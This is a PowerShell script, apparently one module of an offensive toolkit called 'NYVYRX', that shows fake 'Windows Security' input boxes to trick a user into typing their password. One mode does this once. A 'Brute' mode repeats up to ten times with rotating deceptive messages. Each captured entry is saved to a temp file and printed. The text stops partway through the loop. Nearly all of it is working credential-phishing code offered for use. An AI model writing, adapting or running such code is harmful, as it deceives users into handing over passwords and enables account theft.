# NYVYRX Credential Phishing - prompts user for credentials via Windows auth dialog
# Usage: Start or Brute

$action = '{{{POTATO_CMD}}}'

if ($action -eq 'Start') {
    Write-Host "[*] Launching credential phishing prompt..."
    Add-Type -AssemblyName System.Windows.Forms
    $result = [System.Windows.Forms.Interaction]::InputBox(
        "Windows needs your current credentials to continue.",
        "Windows Security",
        ""
    )
    if ($result -and $result.Length -gt 0) {
        $outFile = "$env:TEMP\nyvyrx_phished_$(Get-Date -Format 'yyyyMMdd_HHmmss').txt"
        Set-Content $outFile -Value "USER INPUT: $result"
        Write-Host "[+] Credentials captured: $outFile"
        Write-Host "    Input: $result"
    } else {
        Write-Host "[-] User cancelled or left empty"
    }
} elseif ($action -eq 'Brute') {
    Write-Host "[*] Starting brute-force credential prompt loop (10 attempts)..."
    1..10 | ForEach-Object {
        $i = $_
        Add-Type -AssemblyName System.Windows.Forms
        # Alternate messages to look like different auth prompts
        $msgs = @(
            "Windows Security: Please verify your credentials to continue.",
            "Authentication Required: Enter your password.",
            "Security Update: Please re-authenticate.",
            "Windows needs your current password to proceed."
        )
        $msg = $msgs[$i % $msgs.Count]
        $result = [System.Windows.Forms.Interaction]::InputBox($msg, "Windows Security", "")
        if ($result -and $result.Length -gt 0) {
            $outFile = "$env:TEMP\nyvyrx_brute_$i.txt"
            Set-Content $outFile -Value "ATTEMPT $i : $result"
            Write-Host "[+] Attempt $i captured: $result"
        } else { Write-Host "[-] Attempt $i: user cancelled" }
        Start-Sleep -Seconds 2
